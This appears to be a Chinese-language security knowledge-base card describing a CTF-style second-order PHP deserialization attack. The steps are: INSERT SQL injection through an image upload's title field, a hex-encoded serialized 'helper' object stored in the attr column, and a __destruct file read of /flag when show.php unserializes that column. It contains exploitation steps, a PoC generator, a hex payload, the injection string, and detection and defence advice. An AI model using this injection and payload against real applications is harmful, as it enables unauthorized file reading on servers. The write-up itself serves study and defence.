---
id: web-php-deserialization-sqli-serialized-attr-column-second-order-file-read
title: Insert 注入改写序列化属性列触发二阶反序列化：图片 attr 字段落库后被 show 页反序列化，helper __destruct 任意文件读取
type: scenario
domain: web
path: web/php/deserialization
technique: sqli-insert-serialized-column-second-order-unserialize-file-read
tags:
- php
- deserialization
- second-order
- sqli
- insert-injection
- serialized-column
- file-read
- destruct
- ctf
cve: []
severity: high
confidence: high
status: verified
created: '2026-12-14'
updated: '2026-12-14'
verification:
  verified_by: verifier-V1236
  verified_at: '2026-12-14T09:16:38+08:00'
  notes: 已通读全文并逐张读取全部20张本地图（01、05、06、14-30；其中15-26多为图床失效占位图，其余为 sort 读文件、CSS 注入、二维码、字频/掩码等无关题解截图，与建卡无关）。卡片与原文正文核对一致：check 不校验 title 导致 Insert 注入、宽高 serialize 后存入 attr 列、show.php 对 attr unserialize、helper::__destruct 经 view_files/file_get_contents 读取 config、protected 属性用 \0\0\0 前缀（长度9）及十六进制 0x4f3a... 载荷、注入串 1','1','1','1',0x...,('1.jpg 均与原文逐字一致。原文为 Web 题解场景，无产品/版本信息，未设 affected_versions；cve 为空。重跑 dedup(--limit 20)：仅自身为 duplicate，最相近的 upload-copy-image-webshell 等均为 related/new，非同链；dup-scan 无涉及本卡 pair。路径 web/php/deserialization 合法；标题/别名/正文/id 无比赛名。未验证点：未按目标源码复现属性前缀转换与整链。
url: /docs/web/php/deserialization/web-php-deserialization-sqli-serialized-attr-column-second-order-file-read/
draft: false
kb_aliases:
- 二阶反序列化
- SQL 注入写序列化字段
- attr 列反序列化
- 图片上传 Insert 注入
- helper __destruct 文件读取
- 序列化列落库反序列化
---

## 一句话结论

图片上传系统把图片宽高 `serialize()` 后存入 `attr` 列，展示页 `show.php` 又对查出的 `attr` 直接 `unserialize()`；上传处只校验图片文件、不校验标题 `title`，而 `title` 被直接拼进 `INSERT` 语句，攻击者用 Insert 注入在 `attr` 位置插入一个十六进制编码的恶意序列化对象（`helper` 类，`__destruct` 中调用 `view_files`/`file_get_contents` 读取 `config` 指定路径），随后访问 `show.php` 触发二阶反序列化，读取 `/flag` 等任意文件。

## 原理

- **写入点与落库结构**：正常上传时 SQL 形如 `INSERT INTO images (title,filename,ext,path,attr) VALUES('<标题>','<随机名>.jpg','jpg','pic/<随机名>.jpg','a:2:{s:5:"width";i:...;s:6:"height";i:...;}')`；`attr` 列保存的是 `serialize()` 后的宽高数组。
- **注入点**：上传校验函数 `check()` 只检查文件本身，未检查 `title`，`title` 直接进入 SQL 字符串，构成 Insert 型注入。标题参数受“文件名不能含双引号”限制，因此把含双引号的序列化对象整体写成十六进制字面量（`0x4f3a...`）绕过引号限制。
- **注入构造**：把 `title` 设为 `1','1','1','1',0x<序列化对象hex>),('1.jpg`，闭合第一行五列后注入第二行 `('1','1','1','1',<attr>)`，再让原语句剩余部分把随后的 `('1.jpg',...)` 补成一条合法记录——两条记录都插入成功，其中第一条的 `attr` 即为攻击者指定的序列化对象。
- **二阶触发**：`show.php` 展示图片信息时遍历查询结果并对 `attr` 调用 `unserialize()`；反序列化恢复 `helper` 对象，脚本结束析构触发 `helper::__destruct()`，其内部走 `view_files` 的 `file_get_contents($this->config)` 读取文件并回显，`config` 由对象属性控制（本例 `/flag`）。
- **为什么成立**：SQL 注入只被当作“写数据库”，而序列化列把“数据写入”升级为“对象注入”——只要写入的字符串能通过后续 `unserialize`，就能构造出应用里任何有危险魔术方法的类的实例；这里 `helper` 的 `__destruct` 提供了文件读取 sink。`__construct` 不参与反序列化，属性值完全由攻击者指定。
- **protected 属性编码**：文章按目标源码存取时的转换使用 `\0\0\0` 前缀构造属性名（`s:9:"\0\0\0ifview"`、`s:9:"\0\0\0config"`）；标准 PHP protected 属性序列化为 `\0*\0属性名`，实际利用需按目标源码的存取转换规则调整前缀，长度保持 9。

## 触发条件

- 存在“用户可控字段 → SQL 字符串拼接 → 序列化列落库 → 另一页面 `unserialize` 该列”的数据流。
- 注入字段允许写入足够长的字符串（或可用十六进制字面量/分段注释绕过引号与长度限制）。
- 应用内存在带危险魔术方法（本例 `__destruct` + `file_get_contents`）且可自动加载的类，属性可控制 sink 参数。
- 攻击者可访问触发反序列化的展示页；对文件读取 sink，Web 进程需有目标文件读权限。

## 利用步骤

1. 审计上传/保存逻辑，确认 `title` 未过滤进入 `INSERT`，`attr` 列由 `serialize()` 生成。
2. 审计展示页，确认对 `attr` 直接 `unserialize()`；再在源码中找带 `__destruct`/`__wakeup` 等魔术方法的类与危险 sink（文件读写、命令执行）。
3. 构造对象：`helper{ifview=true, config="/flag"}`，`serialize()` 后按目标属性名编码规则调整 protected 前缀，得到序列化串。
4. 把序列化串转十六进制，拼入 `title` 注入载荷：`1','1','1','1',0x<hex>),('1.jpg`；通过抓包修改上传请求的 `title`/文件名提交。
5. 访问 `show.php` 等展示页，触发 `unserialize` → `__destruct` → `file_get_contents`，读取回显内容。
6. 按需把 `config` 换成其它文件路径；若类中有写文件/命令执行 sink，可进一步升级。

## PoC

```php
<?php
class helper {
    protected $ifview = true;
    protected $config = "/flag";
}
echo serialize(new helper());
// O:6:"helper":2:{s:9:"*ifview";b:1;s:9:"*config";s:5:"/flag";}
// 按目标存取转换改为 \0\0\0 前缀后再 hex 编码：
// 0x4f3a363a2268656c706572223a323a7b733a393a225c305c305c30696676696577223b623a313b733a393a225c305c305c30636f6e666967223b733a353a222f666c6167223b7d
```

```text
POST /upload.php（multipart，filename 改为注入串）
title = 1','1','1','1',0x4f3a363a2268656c706572223a...3b7d),('1.jpg
```

```sql
-- 落库后的等价语句
INSERT INTO images (`title`,`filename`,`ext`,`path`,`attr`) VALUES
('1','1','1','1',0x4f3a...),('1.jpg','f20c76cc4fb41838.jpg','jpg','pic/f20c76cc4fb41838.jpg','a:2:{s:5:"width";i:1264;s:6:"height";i:992;}');
```

```text
访问 show.php -> attr 列 unserialize -> helper::__destruct -> file_get_contents('/flag')
```

## 变体与关联

- 变体：注入点可换成任何能改写序列化列的 SQL 注入（Update/Insert/堆叠）；序列化列也可能是 cookie/session/缓存，本质都是“先写可控序列化串，再让应用反序列化”。
- 变体：sink 从文件读取换成文件写入/删除、命令执行、SSRF，取决于可用类的魔术方法。
- 关联：[[web-php-deserialization-joomla-db-session-unserialize]]（数据库 session 表注入触发反序列化）；[[web-php-deser-wakeup-reference-fake-equality-s-escape-set-sqli-chain]]（反序列化链最终打进 SQL，方向相反）；[[web-php-deserialization-thinkphp32-imagick-memcache-model-db-delete-pop-chain]]（DB 数据进入 POP 链）。
- 边界：应用使用参数化查询、`unserialize` 加 `allowed_classes` 白名单、序列化列做签名校验，或注入字段长度受限且无法用十六进制/分段绕过时失效。

## 检测与防御

- 检测：上传/提交接口的文本字段中出现 `0x4f3a`/`O:` 序列化对象特征或 `),(` 等 Insert 拼接痕迹；数据库中序列化列出现非预期类名；展示页反序列化后出现文件读取/异常对象析构。
- 防御：所有 SQL 使用参数化查询（本例 `title` 必须绑定参数）；不把用户可注入的数据与序列化数据混在同一张表/列；`unserialize` 使用 `allowed_classes` 白名单或改 JSON；对序列化列做 HMAC 签名，防止外部篡改。
- 加固：禁止 `unserialize` 不可信数据；类中避免在 `__destruct`/`__wakeup` 里做文件/命令等危险操作；对图片元数据等结构化字段改用 JSON。
